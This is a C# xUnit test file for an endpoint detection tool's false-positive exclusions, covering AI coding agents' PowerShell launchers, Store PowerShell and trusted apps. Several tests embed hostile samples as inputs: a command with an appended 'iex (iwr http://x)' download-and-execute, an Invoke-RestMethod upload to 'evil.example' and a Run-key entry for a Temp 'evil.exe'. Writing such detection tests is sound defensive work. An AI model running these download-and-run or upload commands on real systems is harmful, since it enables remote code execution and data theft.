using System.Text.Json.Nodes;
using Xunit;

namespace Edr.Core.Tests;

public class FalsePositiveReview1Tests
{
    private sealed class Signers(Dictionary<string, string> map) : ISignerLookup
    {
        public string? SignerOf(string path) => map.GetValueOrDefault(path);
    }

    private static List<JsonObject> Ops(string id) => Profiles.Ops(Profiles.Get(id)!).Select(o => { o.Remove("action"); return o; }).ToList();

    private static List<JsonObject> Realtime(string id) => Ops(id).Where(o => o.Str("blade") == "realtime").ToList();

    private static List<JsonObject> Sigma(string id) => Ops(id).Where(o => o.Str("blade") == "sigma").ToList();

    private const string StorePwsh = @"C:\Program Files\WindowsApps\Microsoft.PowerShell_7.7.0.0_x64__8wekyb3d8bbwe\pwsh.exe";
    private const string Launcher = "$__claudeCodeScript = $env:CLAUDE_CODE_SHELL_LAUNCHER_SCRIPT; $env:CLAUDE_CODE_SHELL_LAUNCHER_SCRIPT = $null; Invoke-Expression -Command $__claudeCodeScript";

    [Fact]
    public void Claude_Codes_launcher_under_Store_PowerShell_is_covered()
    {
        Assert.StartsWith(@"C:\Program Files\WindowsApps\", Profiles.StorePwsh(EdrPaths.ProgramFiles), StringComparison.OrdinalIgnoreCase);
        var cmd = $"\"{StorePwsh}\"  -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command \"{Launcher}\"";
        var none = new Signers([]);
        Assert.NotNull(Detection.RealtimeExcluded([], Realtime("claude-code"), "PowerShell download or in-memory execution", StorePwsh, @"C:\Windows\System32\cmd.exe", cmd, null, none));
        Assert.NotNull(Detection.RealtimeExcluded([], Realtime("claude-code"), "PowerShell download or in-memory execution", StorePwsh, @"C:\Windows\System32\cmd.exe", cmd + " ", null, none));
        Assert.Null(Detection.RealtimeExcluded([], Realtime("claude-code"), "PowerShell download or in-memory execution", StorePwsh, @"C:\Windows\System32\cmd.exe", cmd + "; iex (iwr http://x)", null, none));
        Assert.Null(Detection.RealtimeExcluded([], Realtime("claude-code"), "PowerShell download or in-memory execution", @"C:\Users\x\pwsh.exe", "", cmd.Replace(StorePwsh, @"C:\Users\x\pwsh.exe"), null, none));
    }

    [Fact]
    public void Store_PowerShell_location_rule_is_quiet_only_for_the_real_package()
    {
        var sigma = Sigma("powershell-store");
        var none = new Signers([]);
        Assert.NotNull(Detection.SigmaExcluded(sigma, "System File Execution Location Anomaly", "", none, StorePwsh, "pwsh"));
        Assert.Null(Detection.SigmaExcluded(sigma, "System File Execution Location Anomaly", "", none, @"C:\Users\me\AppData\Local\Temp\pwsh.exe", "pwsh"));
        Assert.Null(Detection.SigmaExcluded(sigma, "Some Other Rule", "", none, StorePwsh, "pwsh"));
    }

    [Fact]
    public void A_command_Claude_Code_was_seen_launching_covers_its_Sigma_hits()
    {
        var p = new ProvenCommands();
        const string cmd = "\"C:\\Program Files\\PowerShell\\7\\pwsh.exe\" -NoProfile -NonInteractive -NoLogo -EncodedCommand dAByAGEAcAB7AGUAeABpAHQAIAAxAH0A";
        Assert.False(p.CoversSigma("PowerShell Base64 Encoded FromBase64String Cmdlet", cmd));
        p.Add(cmd, "claude-code");
        Assert.True(p.CoversSigma("PowerShell Base64 Encoded FromBase64String Cmdlet", "  " + cmd + " "));
        Assert.False(p.CoversSigma("Some Other Sigma Rule", cmd));
        Assert.False(p.CoversSigma("PowerShell Base64 Encoded FromBase64String Cmdlet", cmd + " x"));
        var copy = new ProvenCommands();
        copy.Load(p.ToSaved());
        Assert.Equal("claude-code", copy.ProfileOf(cmd));
        Assert.True(p.TakeDirty());
        Assert.False(p.TakeDirty());
    }

    [Fact]
    public void Antigravity_covers_its_agent_calling_its_local_service_only()
    {
        var sigma = Sigma("antigravity");
        var none = new Signers([]);
        const string parent = @"C:\Users\me\AppData\Local\Programs\antigravity\resources\bin\language_server.exe";
        const string title = "Potential Data Exfiltration Activity Via CommandLine Tools";
        Assert.NotNull(Detection.SigmaExcluded(sigma, title, parent, none, @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -Command \"Invoke-RestMethod -Uri 'http://127.0.0.1:5000/queue'\""));
        Assert.Null(Detection.SigmaExcluded(sigma, title, parent, none, @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -Command \"Invoke-RestMethod -Uri 'https://evil.example/upload'\""));
        Assert.Contains("Gemini", Profiles.Get("antigravity")!.Name);
    }

    [Fact]
    public void KeyPulse_and_FreeSnip_are_trusted_out_of_the_box_in_their_install_folders()
    {
        foreach (var id in new[] { "keypulse", "freesnip", "powershell-store" })
        {
            var p = Profiles.Get(id)!;
            Assert.True(p.Default, id);
            Assert.NotEmpty(p.Detect);
            Assert.Contains(id, Profiles.RefreshedOnUpgrade.Concat(["powershell-store"]));
        }
        var none = new Signers([]);
        Assert.NotNull(Detection.RealtimeExcluded([], Realtime("keypulse"), "Startup entry added or changed (Run key)", @"C:\Users\me\AppData\Local\Programs\KeyPulse\KeyPulse.exe", "", "", null, none));
        Assert.Null(Detection.RealtimeExcluded([], Realtime("keypulse"), "Startup entry added or changed (Run key)", @"C:\Users\me\Downloads\KeyPulse.exe", "", "", null, none));
        Assert.Null(Detection.RealtimeExcluded([], Realtime("keypulse"), "LSASS memory read (credential theft)", @"C:\Users\me\AppData\Local\Programs\KeyPulse\KeyPulse.exe", "", "", null, none));
        var run = $"HKU\\S-1-5-21-1-2-3-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\FreeSnip = \"{EdrPaths.ProgramFiles}\\FreeSnip\\FreeSnip.exe\" --autorun";
        Assert.NotNull(Detection.RealtimeExcluded([], Realtime("freesnip"), "Startup entry added or changed (Run key)", @"C:\Dev\FreeSnip\compiled\FreeSnip.exe", "", run, null, none));
        Assert.Null(Detection.RealtimeExcluded([], Realtime("freesnip"), "Startup entry added or changed (Run key)", @"C:\x\y.exe", "", run.Replace(@"\FreeSnip\FreeSnip.exe", @"\Temp\evil.exe"), null, none));
    }

    [Fact]
    public void Mass_log_clears_become_one_summary()
    {
        var b = new ClearBurst();
        var t = new DateTime(2026, 11, 20, 22, 11, 0);
        Assert.False(b.Add(t, "someone", "System"));
        for (var i = 0; i < 520; i++) Assert.True(b.Add(t.AddSeconds(1), "someone", $"log{i}"));
        Assert.Null(b.TakeSummary(t.AddSeconds(30)));
        var s = b.TakeSummary(t.AddMinutes(3))!;
        Assert.Equal(520, s.Count);
        Assert.Equal(ClearBurst.ListedLogs, s.Logs.Count);
        Assert.Null(b.TakeSummary(t.AddMinutes(4)));
        Assert.False(b.Add(t.AddMinutes(5), "someone", "Security"));
        Assert.False(b.Add(t.AddMinutes(5).AddSeconds(1), "mallory", "System"));
    }

    [Fact]
    public async Task The_malware_list_retries_and_falls_back_to_a_mirror()
    {
        Assert.Equal(2, Edr.Engine.Scanner.FeedSources(EdrConfig.DefaultFeed).Count);
        Assert.Single(Edr.Engine.Scanner.FeedSources("https://example.com/my-list.txt"));
        Assert.All(Edr.Engine.Scanner.DefaultFeedMirrors, m => Assert.StartsWith("https://", m));
        var saved = Edr.Engine.Scanner.FeedRetryDelays;
        Edr.Engine.Scanner.FeedRetryDelays = [TimeSpan.Zero, TimeSpan.Zero];
        try
        {
            var tried = new List<string>();
            var used = await Edr.Engine.Scanner.FetchFeedAsync(u => { tried.Add(u); return u.Contains("jsdelivr") ? Task.CompletedTask : throw new HttpRequestException("DNS"); },
                                                               Edr.Engine.Scanner.FeedSources(EdrConfig.DefaultFeed), CancellationToken.None);
            Assert.Contains("jsdelivr", used);
            tried.Clear();
            var n = 0;
            used = await Edr.Engine.Scanner.FetchFeedAsync(u => { tried.Add(u); return ++n < 3 ? throw new HttpRequestException("DNS") : Task.CompletedTask; }, ["https://example.com/a"], CancellationToken.None);
            Assert.Equal(3, tried.Count);
            await Assert.ThrowsAsync<HttpRequestException>(() => Edr.Engine.Scanner.FetchFeedAsync(_ => throw new HttpRequestException("DNS"), ["https://example.com/a"], CancellationToken.None));
        }
        finally { Edr.Engine.Scanner.FeedRetryDelays = saved; }
    }
}
